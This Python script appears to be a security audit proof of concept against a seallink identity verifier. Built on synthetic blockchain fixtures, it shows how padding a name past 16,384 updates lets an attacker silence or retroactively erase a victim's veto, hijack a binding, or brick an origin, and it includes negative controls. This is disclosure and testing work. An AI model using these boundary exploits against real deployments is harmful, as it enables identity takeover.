#!/usr/bin/env python3
"""PoC for H-S3-03 (Class I — BLOCKER):
`16,384`-Entry (`FORK #3`) Boundary Exploits Against Unmodified `tools/seallink_verifier.py`
(Tested at EXACT Default `max_history_steps = 16,384` with Strict Draft 2020-12 Schema Validation ON!).

Proves ALL 3 BLOCKER Facets against unmodified Tier1Verifier:
  - Facet A1 (Identity Theft): Compromised B_1 opens rogue 0x13 (B_1 -> B_evil) and spams B_1 to
    16,385 updates; victim broadcasts valid 0x10(cand_id) at update #16,386 inside [h_13, deadline).
    Tier1Verifier L7850/L7040 SILENCES victim's 0x10 veto and PROMOTES B_evil!
  - Facet A2 (Cliff Escape): An already-dead 16,385-update B_1 (which refuses NAME_HISTORY_UNAVAILABLE
    on live resolve_name!) launches a fresh 0x13 at update #16,386 and ESCAPES its permanent 16,384
    cliff onto clean B_2 (`ADMIT`!), violating SPEC-02 §1.2(2) & §7!
  - Facet B (Retroactive Veto Erasure): Victim confirms valid 0x10(H_rec) on B_1 as update #16,384
    (at h=749010, cancelling rogue 0x0c at eval_h=749015!). Routine update #16,385 confirms at
    h=749020 <= win_end. At eval_h=749300, L7836 (`_binding_history_over_cap(nrec_pr, win_end)`)
    RETROACTIVELY ERASES Alice's valid #16,384 0x10 veto and PROMOTES rogue B_evil!
  - Facet C1 (Over-Cap 0x0c target_reg Bricks Origin): 0x0c targeting a 16,385-update registration
    hits L7205 (`_binding_history_ok_until(cand_nrec_0c, h_promo)` with check_cap=True) and bricks
    the origin with ORIGIN_STATUS_INCOMPLETE instead of aborted_rec_invalid!
  - Facet C2 (Exact 16,384-Update 0x13 b2_reg Self-Bricks at Step 3): b2_reg with exact 16,384
    updates passes h_13 (L7584) and maturity (L5996), permanently superseding B_1, then Step-3
    update #16,385 permanently fails L6062/L8344 (ORIGIN_STATUS_INCOMPLETE), bricking mode="none"!
  - Negative Controls: Within <= 16,384 updates, victim 0x10 cleanly cancels rogue 0x13 and rogue 0x0c.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"
CAP = 16384  # Exact mainnet default max_name_history_entries!


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h-s3-03:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-h-s3-03:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _bulk_pad_updates(
    upds: list[dict[str, Any]],
    name: str,
    owner_pol: dict[str, Any],
    spk_hex: str,
    count: int,
    h: int,
    bh_h: str,
    bt_h: int,
    prefix: str,
) -> None:
    """Append `count` valid owner-authored OP_NAME_UPDATE entries at confirmed height `h`."""
    out_hex = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(spk_hex), name=name.encode(), value=b"{}").hex()
    prev_txid = upds[-1]["txid"]
    prev_vout = upds[-1]["vout"]
    for i in range(count):
        tid = f"{prefix}{i:056x}"
        upds.append({
            "block_hash": bh_h,
            "block_time": bt_h,
            "confirmed_height": h,
            "op": "NAME_UPDATE",
            "output_script_hex": out_hex,
            "owner_policy": owner_pol,
            "prev_input": {
                "sighash_bytes": [0x01],
                "txid": prev_txid,
                "vout": prev_vout,
                "witness_policy": owner_pol,
            },
            "txid": tid,
            "vout": 0,
        })
        prev_txid = tid
        prev_vout = 0


def _append_one_update(
    upds: list[dict[str, Any]],
    name: str,
    owner_pol: dict[str, Any],
    spk_hex: str,
    h: int,
    btimes: dict[str, int],
    txid: str,
    *,
    val: dict[str, Any] | None = None,
    opreturn_hex: str | None = None,
) -> dict[str, Any]:
    val_b = b"{}" if not val else sl.jcs_encode(val)
    out_hex = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(spk_hex), name=name.encode(), value=val_b).hex()
    prev = upds[-1]
    u: dict[str, Any] = {
        "block_hash": _bh(h),
        "block_time": btimes[str(h)],
        "confirmed_height": h,
        "op": "NAME_UPDATE",
        "output_script_hex": out_hex,
        "owner_policy": owner_pol,
        "prev_input": {
            "sighash_bytes": [0x01],
            "txid": prev["txid"],
            "vout": prev["vout"],
            "witness_policy": owner_pol,
        },
        "txid": txid,
        "vout": 0,
    }
    if opreturn_hex is not None:
        u["opreturn_hex"] = opreturn_hex
    upds.append(u)
    return u


def _make_base_env(*, rec_mode: str = "dual_party_delayed") -> dict[str, Any]:
    tip_h = 750000
    now = 1770000000
    blks = {_bh(h): h for h in range(748000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}

    fund_k = _kp("funder")
    fund_txid = _h32("fund")
    ki_o, ki_cred = _kp("iss-o"), _kp("iss-cred")
    kb1, kb2, k_bs, k_ss = _kp("b1"), _kp("b2"), _kp("bs"), _kp("ss")
    kd, ka = _kp("disp"), _kp("arb")
    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    ch: dict[str, Any] = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(748000),
                "block_time": btimes["748000"],
                "confirmed_height": 748000,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1_000_000}},
            }
        },
    }

    def w_in(ptx: str = fund_txid, pv: int = 0, ki: dict[str, Any] = fund_k) -> dict[str, Any]:
        return make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

    def add_tx(txid: str, h: int, outputs: dict[str, Any], inputs: list[dict[str, Any]] | None = None, opret: str | None = None, version: int | None = None) -> None:
        outs = copy.deepcopy(outputs)
        if opret is not None and "0" not in outs:
            outs["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
        tx: dict[str, Any] = {
            "block_hash": _bh(h),
            "block_time": btimes[str(h)],
            "confirmed_height": h,
            "inputs": inputs if inputs is not None else [w_in()],
            "outputs": outs,
        }
        if version is not None:
            tx["version"] = version
        ch["txs"][txid] = tx

    def add_name(name: str, reg: dict[str, Any], pol: dict[str, Any], val: dict[str, Any], fh: int, uh: int) -> dict[str, Any]:
        rec = make_name_history(name, reg, pol, val, first_height=fh, update_height=uh, firstupdate_self_funded=True)
        for u in rec["updates"]:
            u["block_hash"] = _bh(u["confirmed_height"])
            u["block_time"] = btimes[str(u["confirmed_height"])]
        ch["names"][name] = rec
        return rec

    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name("id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, 748000, 748100)

    bseal_tx, sseal_tx, rseal_tx = _h32(f"bs-{rec_mode}"), _h32(f"ss-{rec_mode}"), _h32(f"rs-{rec_mode}")
    add_tx(bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    nr_obj: dict[str, Any] = {"mode": "none"}
    if rec_mode == "dual_party_delayed":
        nr_obj = {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        }
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/b1", "intended_owner_policy": kb1["owner_pol"]},
        "genesis": GENESIS,
        "issuer": iss_role_pin,
        "name_recovery": nr_obj,
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32(f"req-{rec_mode}"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kb1["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = _h32(f"orig-atx-{rec_mode}")
    add_tx(orig_atx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1_reg = {"txid": _h32(f"b1-fu-{rec_mode}"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/b1",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb1["owner_pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    bind_tx = _h32(f"bind-{rec_mode}")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(bind_tx, 748500, {}, inputs=[w_in(bseal_tx, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(b1_obj), reg_txid_hex=b1_reg["txid"], reg_vout=0).hex())
    add_name("id/b1", b1_reg, kb1["owner_pol"], {"link": {"origin": oid}}, 748400, 748600)

    b2_reg = {"txid": _h32(f"b2-fu-{rec_mode}"), "vout": 0}
    offer_tx = _h32(f"b2-off-{rec_mode}")
    b2_rec = add_name("id/b2", b2_reg, kb2["owner_pol"], {}, 748700, 748800)
    _append_one_update(b2_rec["updates"], "id/b2", kb2["owner_pol"], kb2["p2wpkh_spk"], 748900, btimes, offer_tx)
    add_tx(offer_tx, 748900, {"1": {"script_pubkey_hex": kb2["p2wpkh_spk"], "value_sat": 1000}}, inputs=[w_in(b2_rec["updates"][1]["txid"], 0, kb2)], version=0x7100)

    b2_vol_obj = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": offer_tx, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS,
        "name": "id/b2",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb2["owner_pol"],
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": sl.object_id(b1_obj),
        "type": "seallink-name-binding/1",
    }
    ob = {
        "name_binding": b1_obj,
        "name_binding_txid": bind_tx,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
    }
    return {
        "ch": ch,
        "ob": ob,
        "iss_pin": iss_pin,
        "oid": oid,
        "b1_obj": b1_obj,
        "b1_reg": b1_reg,
        "b2_reg": b2_reg,
        "b2_vol_obj": b2_vol_obj,
        "offer_tx": offer_tx,
        "kb1": kb1,
        "kb2": kb2,
        "vac_pol": vac_pol,
        "vac_spk": vac_spk,
        "vac_ws": vac_ws,
        "rseal_tx": rseal_tx,
        "btimes": btimes,
        "w_in": w_in,
        "add_tx": add_tx,
    }


def main() -> None:
    # =========================================================================
    # FACET A1: Thief silences victim's 0x10 veto on rogue 0x13 by spamming B_1 > 16,384
    # =========================================================================
    env_a1 = _make_base_env(rec_mode="none")
    v = Tier1Verifier(
        trusted_origin_issuer_pins=[env_a1["iss_pin"]],
        enabled_modules=ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )
    assert v.max_history_steps == CAP
    b2_id = sl.object_id(env_a1["b2_vol_obj"])
    tx13_id = _h32("a1-tx13")
    f13 = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=env_a1["b2_reg"]["txid"], b2_reg_vout=0, delay_blocks=144).hex()
    # B_1 launches rogue 0x13 at h=749000 (update #3)
    b1_upds = env_a1["ch"]["names"]["id/b1"]["updates"]
    prev_b1_tx = b1_upds[-1]["txid"]
    _append_one_update(b1_upds, "id/b1", env_a1["kb1"]["owner_pol"], env_a1["kb1"]["p2wpkh_spk"], 749000, env_a1["btimes"], tx13_id, opreturn_hex=f13)
    env_a1["add_tx"](
        tx13_id,
        749000,
        {},
        inputs=[env_a1["w_in"](prev_b1_tx, 0, env_a1["kb1"]), env_a1["w_in"](env_a1["offer_tx"], 1, env_a1["kb2"])],
        opret=f13,
        version=0x7100,
    )
    # B_2 activates Step 3 at maturity h=749144
    _append_one_update(
        env_a1["ch"]["names"]["id/b2"]["updates"],
        "id/b2",
        env_a1["kb2"]["owner_pol"],
        env_a1["kb2"]["p2wpkh_spk"],
        749144,
        env_a1["btimes"],
        _h32("a1-b2-s3"),
        val={"link": {"origin": env_a1["oid"]}},
    )
    ob_a1 = {**env_a1["ob"], "voluntary_rebind_bindings": [env_a1["b2_vol_obj"]]}

    # Negative Control A1: Without over-cap spam, victim's 0x10 at h=749020 CANCELS rogue 0x13 -> B_1 preserved!
    ch_a1_neg = copy.deepcopy(env_a1["ch"])
    _append_one_update(
        ch_a1_neg["names"]["id/b1"]["updates"],
        "id/b1",
        env_a1["kb1"]["owner_pol"],
        env_a1["kb1"]["p2wpkh_spk"],
        749020,
        env_a1["btimes"],
        _h32("a1-neg-10"),
        opreturn_hex=sl.encode_opreturn(0x10, b2_id).hex(),
    )
    st_neg, err_neg = v.verify_origin_and_status(ob_a1, ChainView(ch_a1_neg))
    assert err_neg is None and st_neg is not None and st_neg["binding"]["name"] == "id/b1", (st_neg, err_neg)
    print("[PASS] Negative control A1: <=16,384 updates -> victim 0x10 cancels rogue 0x13, preserving id/b1")

    # Exploit A1: Thief spams B_1 to 16,385 updates at h=749010, victim sends valid 0x10 at h=749020 (#16,386) -> SILENCED, B_evil PROMOTES!
    ch_a1_exp = copy.deepcopy(env_a1["ch"])
    b1_u_exp = ch_a1_exp["names"]["id/b1"]["updates"]
    _bulk_pad_updates(b1_u_exp, "id/b1", env_a1["kb1"]["owner_pol"], env_a1["kb1"]["p2wpkh_spk"], CAP + 1 - len(b1_u_exp), 749010, _bh(749010), env_a1["btimes"]["749010"], "a1000001")
    assert len(b1_u_exp) == CAP + 1  # 16,385
    _append_one_update(b1_u_exp, "id/b1", env_a1["kb1"]["owner_pol"], env_a1["kb1"]["p2wpkh_spk"], 749020, env_a1["btimes"], _h32("a1-vic-10"), opreturn_hex=sl.encode_opreturn(0x10, b2_id).hex())
    st_a1, err_a1 = v.verify_origin_and_status(ob_a1, ChainView(ch_a1_exp))
    assert err_a1 is None and st_a1 is not None and st_a1["binding"]["name"] == "id/b2", (st_a1, err_a1)
    print("[EXPLOIT CONFIRMED — Facet A1] Over-cap B_1 (16,385 updates) SILENCES victim's 0x10 (#16,386) on rogue 0x13 -> thief's id/b2 PROMOTED!")

    # =========================================================================
    # FACET A2: Already-dead 16,385-update B_1 escapes permanent 16,384 cliff via fresh 0x13!
    # =========================================================================
    env_a2 = _make_base_env(rec_mode="none")
    b1_u_a2 = env_a2["ch"]["names"]["id/b1"]["updates"]
    _bulk_pad_updates(b1_u_a2, "id/b1", env_a2["kb1"]["owner_pol"], env_a2["kb1"]["p2wpkh_spk"], CAP + 1 - len(b1_u_a2), 748950, _bh(748950), env_a2["btimes"]["748950"], "a2000001")
    assert len(b1_u_a2) == CAP + 1  # 16,385 BEFORE h_13!
    # Confirm B_1 is dead at h=748999 (resolve_name refuses NAME_HISTORY_UNAVAILABLE!)
    _, rerr_dead = v.resolve_name("id/b1", ChainView(env_a2["ch"]), at_height=748999)
    assert rerr_dead == "NAME_HISTORY_UNAVAILABLE", rerr_dead
    # Now dead B_1 emits 0x13 at h=749000 as update #16,386!
    b2_id_a2 = sl.object_id(env_a2["b2_vol_obj"])
    tx13_a2 = _h32("a2-tx13")
    f13_a2 = sl.encode_opreturn(0x13, b2_id_a2, b2_reg_txid_hex=env_a2["b2_reg"]["txid"], b2_reg_vout=0, delay_blocks=144).hex()
    prev_a2_tx = b1_u_a2[-1]["txid"]
    _append_one_update(b1_u_a2, "id/b1", env_a2["kb1"]["owner_pol"], env_a2["kb1"]["p2wpkh_spk"], 749000, env_a2["btimes"], tx13_a2, opreturn_hex=f13_a2)
    env_a2["add_tx"](
        tx13_a2,
        749000,
        {},
        inputs=[env_a2["w_in"](prev_a2_tx, 0, env_a2["kb1"]), env_a2["w_in"](env_a2["offer_tx"], 1, env_a2["kb2"])],
        opret=f13_a2,
        version=0x7100,
    )
    _append_one_update(
        env_a2["ch"]["names"]["id/b2"]["updates"],
        "id/b2",
        env_a2["kb2"]["owner_pol"],
        env_a2["kb2"]["p2wpkh_spk"],
        749144,
        env_a2["btimes"],
        _h32("a2-b2-s3"),
        val={"link": {"origin": env_a2["oid"]}},
    )
    ob_a2 = {**env_a2["ob"], "voluntary_rebind_bindings": [env_a2["b2_vol_obj"]]}
    st_a2, err_a2 = v.verify_origin_and_status(ob_a2, ChainView(env_a2["ch"]))
    assert err_a2 is None and st_a2 is not None and st_a2["binding"]["name"] == "id/b2", (st_a2, err_a2)
    print("[EXPLOIT CONFIRMED — Facet A2] Dead 16,385-update B_1 (NAME_HISTORY_UNAVAILABLE at 748999) launches fresh 0x13 (#16,386) and ESCAPES permanent 16,384 cliff onto id/b2!")

    # =========================================================================
    # FACET B: Update #16,385 retroactively ERASES Alice's valid confirmed #16,384 0x10 veto!
    # =========================================================================
    env_b = _make_base_env(rec_mode="dual_party_delayed")
    b2_rec_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/b2",
        "network": "main",
        "next_recovery_policy": env_b["vac_pol"],
        "next_recovery_vout": 1,
        "origin_id": env_b["oid"],
        "owner_policy": env_b["kb2"]["owner_pol"],
        "registration": env_b["b2_reg"],
        "seq": 2,
        "supersedes_binding_id": sl.object_id(env_b["b1_obj"]),
        "type": "seallink-name-binding/1",
    }
    # Give b2_reg link.origin on FIRSTUPDATE for clean 0x0c target
    b2_fu_rec = make_name_history("id/b2", env_b["b2_reg"], env_b["kb2"]["owner_pol"], {"link": {"origin": env_b["oid"]}}, first_height=748700, update_height=748800, firstupdate_self_funded=True)
    for u in b2_fu_rec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = env_b["btimes"][str(u["confirmed_height"])]
    env_b["ch"]["names"]["id/b2"] = b2_fu_rec
    h_rec_b = sl.object_id(b2_rec_obj)
    rec_tx_b = _h32("b-rec-tx")
    env_b["ch"]["txs"][env_b["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_tx_b
    env_b["add_tx"](
        rec_tx_b,
        749000,  # matures at 749144
        {"1": {"script_pubkey_hex": env_b["vac_spk"], "value_sat": 1000}},
        inputs=[{"prev_txid": env_b["rseal_tx"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, env_b["vac_ws"].hex()]}],
        opret=sl.encode_opreturn(0x0c, h_rec_b, reg_txid_hex=env_b["b2_reg"]["txid"], reg_vout=0).hex(),
    )
    ob_b = {**env_b["ob"], "recovery_bindings": [b2_rec_obj]}
    # Pad B_1 to 16,383 updates before 0x10, then Alice confirms VALID 0x10(H_rec) at h=749010 as update #16,384!
    b1_u_b = env_b["ch"]["names"]["id/b1"]["updates"]
    _bulk_pad_updates(b1_u_b, "id/b1", env_b["kb1"]["owner_pol"], env_b["kb1"]["p2wpkh_spk"], CAP - 1 - len(b1_u_b), 748990, _bh(748990), env_b["btimes"]["748990"], "b0000001")
    _append_one_update(b1_u_b, "id/b1", env_b["kb1"]["owner_pol"], env_b["kb1"]["p2wpkh_spk"], 749010, env_b["btimes"], _h32("b-alice-10"), opreturn_hex=sl.encode_opreturn(0x10, h_rec_b).hex())
    assert len(b1_u_b) == CAP  # Exact update #16,384!

    # Check at eval_h=749015 (AND at tip 750000 before #16,385): Alice's #16,384 0x10 CANCELLED the rogue 0x0c!
    st_b_before, err_b_before = v.verify_origin_and_status(ob_b, ChainView(copy.deepcopy(env_b["ch"])), at_height=749015)
    assert err_b_before is None and st_b_before is not None and st_b_before["binding"]["name"] == "id/b1", (st_b_before, err_b_before)
    assert st_b_before["recovery_events"][0]["outcome"] == "cancelled_restored", st_b_before["recovery_events"]

    # Now ONE routine frameless update #16,385 confirms on B_1 at h=749020 (<= 749143 = deadline - 1)!
    _append_one_update(b1_u_b, "id/b1", env_b["kb1"]["owner_pol"], env_b["kb1"]["p2wpkh_spk"], 749020, env_b["btimes"], _h32("b-routine-16385"))
    assert len(b1_u_b) == CAP + 1  # 16,385!
    st_b_after, err_b_after = v.verify_origin_and_status(ob_b, ChainView(env_b["ch"]))
    assert err_b_after is None and st_b_after is not None and st_b_after["binding"]["name"] == "id/b2", (st_b_after, err_b_after)
    assert st_b_after["recovery_events"][0]["outcome"] == "promoted", st_b_after["recovery_events"]
    print("[EXPLOIT CONFIRMED — Facet B] Update #16,385 at h=749020 RETROACTIVELY ERASED Alice's valid #16,384 0x10 veto (cancelled at 749015) and PROMOTED rogue id/b2!")

    # =========================================================================
    # FACET C1: Over-cap 0x0c target_reg (16,385 updates) BRICKS origin with ORIGIN_STATUS_INCOMPLETE!
    # =========================================================================
    env_c1 = _make_base_env(rec_mode="dual_party_delayed")
    b2_c1 = make_name_history("id/b2", env_c1["b2_reg"], env_c1["kb2"]["owner_pol"], {"link": {"origin": env_c1["oid"]}}, first_height=748700, update_height=748800, firstupdate_self_funded=True)
    for u in b2_c1["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = env_c1["btimes"][str(u["confirmed_height"])]
    _bulk_pad_updates(b2_c1["updates"], "id/b2", env_c1["kb2"]["owner_pol"], env_c1["kb2"]["p2wpkh_spk"], CAP + 1 - len(b2_c1["updates"]), 748950, _bh(748950), env_c1["btimes"]["748950"], "c1000001")
    assert len(b2_c1["updates"]) == CAP + 1  # 16,385!
    env_c1["ch"]["names"]["id/b2"] = b2_c1
    rec_tx_c1 = _h32("c1-rec-tx")
    env_c1["ch"]["txs"][env_c1["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_tx_c1
    env_c1["add_tx"](
        rec_tx_c1,
        749000,
        {"1": {"script_pubkey_hex": env_c1["vac_spk"], "value_sat": 1000}},
        inputs=[{"prev_txid": env_c1["rseal_tx"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, env_c1["vac_ws"].hex()]}],
        opret=sl.encode_opreturn(0x0c, _h32("c1-cand"), reg_txid_hex=env_c1["b2_reg"]["txid"], reg_vout=0).hex(),
    )
    st_c1, err_c1 = v.verify_origin_and_status(env_c1["ob"], ChainView(env_c1["ch"]))
    assert st_c1 is None and err_c1 == "ORIGIN_STATUS_INCOMPLETE", (st_c1, err_c1)
    print(f"[EXPLOIT CONFIRMED — Facet C1] Over-cap 0x0c target_reg (16,385 updates) BRICKS origin -> {err_c1} (instead of aborted_rec_invalid preserving B_1)!")

    # =========================================================================
    # FACET C2: Exact 16,384-update 0x13 b2_reg promotes (superseding B_1), then Step-3 #16,385 self-bricks!
    # =========================================================================
    env_c2 = _make_base_env(rec_mode="none")
    b2_u_c2 = env_c2["ch"]["names"]["id/b2"]["updates"]
    # Pad b2_reg to EXACTLY 16,384 updates BEFORE h_13=749000 (after offer_tx at 748900)
    _bulk_pad_updates(b2_u_c2, "id/b2", env_c2["kb2"]["owner_pol"], env_c2["kb2"]["p2wpkh_spk"], CAP - len(b2_u_c2), 748950, _bh(748950), env_c2["btimes"]["748950"], "c2000001")
    assert len(b2_u_c2) == CAP  # Exact 16,384!
    b2_id_c2 = sl.object_id(env_c2["b2_vol_obj"])
    tx13_c2 = _h32("c2-tx13")
    f13_c2 = sl.encode_opreturn(0x13, b2_id_c2, b2_reg_txid_hex=env_c2["b2_reg"]["txid"], b2_reg_vout=0, delay_blocks=144).hex()
    b1_u_c2 = env_c2["ch"]["names"]["id/b1"]["updates"]
    prev_c2_tx = b1_u_c2[-1]["txid"]
    _append_one_update(b1_u_c2, "id/b1", env_c2["kb1"]["owner_pol"], env_c2["kb1"]["p2wpkh_spk"], 749000, env_c2["btimes"], tx13_c2, opreturn_hex=f13_c2)
    env_c2["add_tx"](
        tx13_c2,
        749000,
        {},
        inputs=[env_c2["w_in"](prev_c2_tx, 0, env_c2["kb1"]), env_c2["w_in"](env_c2["offer_tx"], 1, env_c2["kb2"])],
        opret=f13_c2,
        version=0x7100,
    )
    # Step-3 activation update at h=749145 is update #16,385!
    _append_one_update(b2_u_c2, "id/b2", env_c2["kb2"]["owner_pol"], env_c2["kb2"]["p2wpkh_spk"], 749145, env_c2["btimes"], _h32("c2-b2-s3"), val={"link": {"origin": env_c2["oid"]}})
    assert len(b2_u_c2) == CAP + 1
    ob_c2 = {**env_c2["ob"], "voluntary_rebind_bindings": [env_c2["b2_vol_obj"]]}
    # Confirm B_1 is permanently superseded (assert_binding_id=B_1 -> ORIGIN_BINDING_INVALID at maturity!)
    _, err_c2_sup = v.verify_origin_and_status(ob_c2, ChainView(env_c2["ch"]), assert_binding_id=sl.object_id(env_c2["b1_obj"]))
    assert err_c2_sup == "ORIGIN_BINDING_INVALID", err_c2_sup
    # Confirm active B_2 is permanently bricked with ORIGIN_STATUS_INCOMPLETE!
    st_c2, err_c2 = v.verify_origin_and_status(ob_c2, ChainView(env_c2["ch"]))
    assert st_c2 is None and err_c2 == "ORIGIN_STATUS_INCOMPLETE", (st_c2, err_c2)
    print(f"[EXPLOIT CONFIRMED — Facet C2] Exact 16,384-update 0x13 b2_reg promotes (superseding B_1 -> {err_c2_sup}), then Step-3 #16,385 self-bricks mode='none' -> {err_c2}!")
    print("ALL H-S3-03 ASSERTIONS PASSED AT EXACT 16,384/16,385 BOUNDARY (Class I — BLOCKER).")


if __name__ == "__main__":
    main()
